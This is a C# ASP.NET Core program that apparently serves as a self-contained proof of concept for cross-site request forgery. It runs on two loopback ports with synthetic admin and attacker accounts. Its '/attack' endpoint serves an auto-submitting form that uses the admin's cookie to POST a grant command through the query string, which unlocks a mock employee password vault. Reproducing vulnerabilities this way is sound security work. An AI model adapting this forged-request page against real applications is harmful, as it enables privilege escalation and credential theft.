using System.Security.Claims;
using Microsoft.AspNetCore.Authentication;
using Microsoft.AspNetCore.Authentication.Cookies;
using Microsoft.AspNetCore.Mvc;

const string AttackerAccount = "bbounty@test.com";
const string AdminAccount = "ops@corp.test";
const int GrantCommand = 1337;
const string GrantCommandText = "1337";
const string ProtectedPassword = "Orbit!2026#";

var builder = WebApplication.CreateBuilder(args);
var firstListener = GetFreePort();
var secondListener = GetFreePort();
builder.WebHost.UseUrls(
    $"http://127.0.0.1:{firstListener}",
    $"http://127.0.0.1:{secondListener}");
builder.Logging.ClearProviders();
builder.Services.AddAuthorization();
builder.Services.AddSingleton<SyntheticStore>();

var app = builder.Build();

app.Use(async (context, next) =>
{
    var account = context.Request.Cookies["synthetic-auth"];
    if (account is AdminAccount or AttackerAccount)
    {
        context.User = new ClaimsPrincipal(new ClaimsIdentity(
            [
                new Claim(ClaimTypes.NameIdentifier, account),
                new Claim(
                    ClaimTypes.Role,
                    account == AdminAccount ? "Admin" : "User")
            ],
            authenticationType: "SyntheticCookie"));
    }

    await next(context);
});
app.UseAuthorization();

app.MapPost("/admin/grant", (
    int[] command,
    [FromServices] SyntheticStore store,
    HttpContext context) =>
{
    if (command is not [GrantCommand])
    {
        return Results.BadRequest();
    }

    store.AttackerGranted = true;
    var account =
        context.User.FindFirst(ClaimTypes.NameIdentifier)?.Value ?? "unknown";
    var origin = context.Request.Headers.Origin.ToString();
    return Results.Content(
        $$"""
        <!doctype html>
        <html>
        <head>
          <meta charset="utf-8">
          <title>Authorization updated</title>
          <style>
            body { font-family: system-ui, sans-serif; margin: 3rem; color: #172033; }
            main { max-width: 52rem; }
            code { background: #eef2f7; padding: .15rem .35rem; border-radius: .25rem; }
          </style>
        </head>
        <body>
          <main>
            <h1>Authorization updated</h1>
            <p>Signed-in administrator: <strong>{{account}}</strong></p>
            <p>Request origin: <code>{{origin}}</code></p>
            <p>Bound command: <strong>{{command[0]}}</strong></p>
            <p>Granted account: <strong>{{AttackerAccount}}</strong></p>
          </main>
        </body>
        </html>
        """,
        "text/html");
}).RequireAuthorization(policy => policy.RequireRole("Admin"));

app.MapPost("/admin/explicit-query", (
    [FromQuery] int[] command,
    [FromServices] SyntheticStore store) =>
{
    if (command is not [GrantCommand])
    {
        return Results.BadRequest();
    }

    store.ExplicitQueryGranted = true;
    return Results.Text($"explicit-query={command[0]}");
}).RequireAuthorization(policy => policy.RequireRole("Admin"));

app.MapPost("/admin/explicit-body", (
    [FromBody] int[] command,
    [FromServices] SyntheticStore store) =>
{
    if (command is not [GrantCommand])
    {
        return Results.BadRequest();
    }

    store.ExplicitBodyGranted = true;
    return Results.Text($"explicit-body={command[0]}");
}).RequireAuthorization(policy => policy.RequireRole("Admin"));

app.MapPost("/admin/string-array", (
    string[] command,
    [FromServices] SyntheticStore store) =>
{
    if (command is not [GrantCommandText])
    {
        return Results.BadRequest();
    }

    store.StringArrayGranted = true;
    return Results.Text($"string-array={command[0]}");
}).RequireAuthorization(policy => policy.RequireRole("Admin"));

app.MapGet("/login/{account}", (string account, HttpContext context) =>
{
    if (account is not (AdminAccount or AttackerAccount))
    {
        return Results.BadRequest();
    }

    context.Response.Cookies.Append(
        "synthetic-auth",
        account,
        new CookieOptions
        {
            HttpOnly = true,
            SameSite = SameSiteMode.Lax,
            Path = "/"
        });
    return Results.Text($"authenticated={account}");
});

app.MapGet("/state", (
    [FromServices] SyntheticStore store,
    HttpContext context) =>
{
    var account =
        context.User.FindFirst(ClaimTypes.NameIdentifier)?.Value ?? "anonymous";
    return Results.Text(
        $"authenticated={account}; unannotated={store.AttackerGranted}; " +
        $"explicitQuery={store.ExplicitQueryGranted}; " +
        $"explicitBody={store.ExplicitBodyGranted}; " +
        $"stringArray={store.StringArrayGranted}");
});

app.MapGet("/protected", (
    [FromServices] SyntheticStore store,
    HttpContext context) =>
{
    var account =
        context.User.FindFirst(ClaimTypes.NameIdentifier)?.Value ?? "anonymous";
    var allowed =
        account == AttackerAccount && store.AttackerGranted;
    var password = allowed ? ProtectedPassword : "Unavailable";
    var status = allowed ? "200 OK" : "403 Forbidden";
    var statusClass = allowed ? "allowed" : "denied";

    if (!allowed)
    {
        context.Response.StatusCode = StatusCodes.Status403Forbidden;
    }

    return Results.Content(
        $$"""
        <!doctype html>
        <html>
        <head>
          <meta charset="utf-8">
          <title>Employee password vault</title>
          <style>
            body { font-family: system-ui, sans-serif; margin: 3rem; color: #172033; }
            main { max-width: 52rem; }
            .denied { color: #9f1d2c; font-weight: 700; }
            .allowed { color: #166534; font-weight: 700; }
            code { background: #eef2f7; padding: .2rem .4rem; border-radius: .25rem; }
          </style>
        </head>
        <body>
          <main>
            <h1>Employee password vault</h1>
            <p>Signed-in account: <strong>{{account}}</strong></p>
            <p>Authorization result: <span class="{{statusClass}}">{{status}}</span></p>
            <p>Employee password: <code>{{password}}</code></p>
          </main>
        </body>
        </html>
        """,
        "text/html");
}).RequireAuthorization();

app.MapGet("/attack", (HttpContext context) =>
{
    var currentPort = context.Connection.LocalPort;
    var targetPort = app.Urls
        .Select(url => new Uri(url).Port)
        .Single(port => port != currentPort);
    var action =
        $"http://127.0.0.1:{targetPort}/admin/grant?command=" +
        GrantCommand;

    return Results.Content(
        $$"""
        <!doctype html>
        <html>
        <head>
          <meta charset="utf-8">
          <title>Partner document preview</title>
          <style>
            body { font-family: system-ui, sans-serif; margin: 3rem; color: #172033; }
          </style>
        </head>
        <body>
          <h1>Partner document preview</h1>
          <p>Preparing the requested employee document...</p>
          <form id="attack" action="{{action}}" method="post">
            <button type="submit">Continue</button>
          </form>
          <script>document.getElementById('attack').submit();</script>
        </body>
        </html>
        """,
        "text/html");
});

await app.StartAsync();
Console.WriteLine($"URLS={string.Join(',', app.Urls)}");
await app.WaitForShutdownAsync();

static int GetFreePort()
{
    using var listener = new System.Net.Sockets.TcpListener(
        System.Net.IPAddress.Loopback,
        0);
    listener.Start();
    return ((System.Net.IPEndPoint)listener.LocalEndpoint).Port;
}

public sealed class SyntheticStore
{
    public bool AttackerGranted { get; set; }
    public bool ExplicitQueryGranted { get; set; }
    public bool ExplicitBodyGranted { get; set; }
    public bool StringArrayGranted { get; set; }
}
